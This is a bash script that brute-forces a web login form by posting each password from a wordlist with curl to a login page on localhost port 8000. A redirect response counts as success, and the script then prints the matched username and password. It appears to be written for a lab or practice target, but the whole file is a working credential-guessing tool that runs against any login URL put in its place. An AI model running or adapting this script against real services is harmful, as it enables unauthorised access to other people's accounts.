#!/usr/bin/env bash

greenColour="\e[0;32m\033[1m"
endColour="\033[0m\e[0m"
redColour="\e[0;31m\033[1m"
blueColour="\e[0;34m\033[1m"
yellowColour="\e[0;33m\033[1m"
purpleColour="\e[0;35m\033[1m"
turquoiseColour="\e[0;36m\033[1m"
grayColour="\e[0;37m\033[1m"

main_url='http://127.0.0.1:8000/login1.php?msg=1'

function ctrl_c(){
  echo -e "\n\t${redColour}[!] Exiting...${endColour}"
  tput cnorm; exit 1
}

trap ctrl_c SIGINT

function help_pannel(){
  echo -e "\n\t${turquoiseColour}-------------------- HELP PANNEL --------------------${endColour}"
  echo -e "\n\t${greenColour}[+]${endColour} ${blueColour}-u${endColour} ${purpleColour}Write an Knowledge User of the server${endColour}"
  echo -e "\t${greenColour}[+]${endColour} ${blueColour}-p${endColour} ${purpleColour}Write the wordlist that you will user${endColour}"
  echo -e "\t${greenColour}[+]${endColour} ${blueColour}-h${endColour} ${purpleColour}print help${endColour}"
}

function check_variables(){
  echo -e "\n\t${yellowColour} -------------------- Provided Data --------------------${endColour}"
  if [[ -f "$2" ]]; then
    echo -e "\n\t${blueColour}[+]${endColour} ${greenColour}User:${endColour} ${turquoiseColour}$1${endColour}"
    echo -e "\t${blueColour}[+]${endColour} ${greenColour}Wordlist:${endColour} ${turquoiseColour}$2${endColour}"
    echo -e "\t${blueColour}[+]${endColour} ${greenColour}Url:${endColour} ${turquoiseColour}$main_url${endColour}"
    start_attack $1 $2
  else
    echo -e "\n\t${redColour}[!] The wordlist '$2' Does not exists${endColour}"
  fi
}

function start_attack(){
  echo -e "\n\t${redColour} -------------------- Starting Attack --------------------${endColour}"
  tput civis
  while IFS= read -r password; do
    request=$(curl -s -d "uid=$1&password=$password" -o /dev/null -w "%{http_code}\n" $main_url)
    if [[ $request -eq 302 ]]; then
      echo -e "\n\t${greenColour}[+]${endColour} ${blueColour}User:${endColour} ${turquoiseColour}$1${endColour} - ${blueColour}Password:${endColour} ${turquoiseColour}$password${endColour}"
      tput cnorm
      break
    fi
  done < $2
}

declare -i counter=0

while getopts "u:p:h" arg; do
  case $arg in
    u) user=$OPTARG; let counter+=2;;
    p) password_file=$OPTARG; let counter+=2;; 
    h) ;;
  esac
done

figlet "Testing Password" | lolcat -f | boxes -d tex-box

if [[ $counter -eq 4 ]]; then
  check_variables $user $password_file
else
  help_pannel
fi
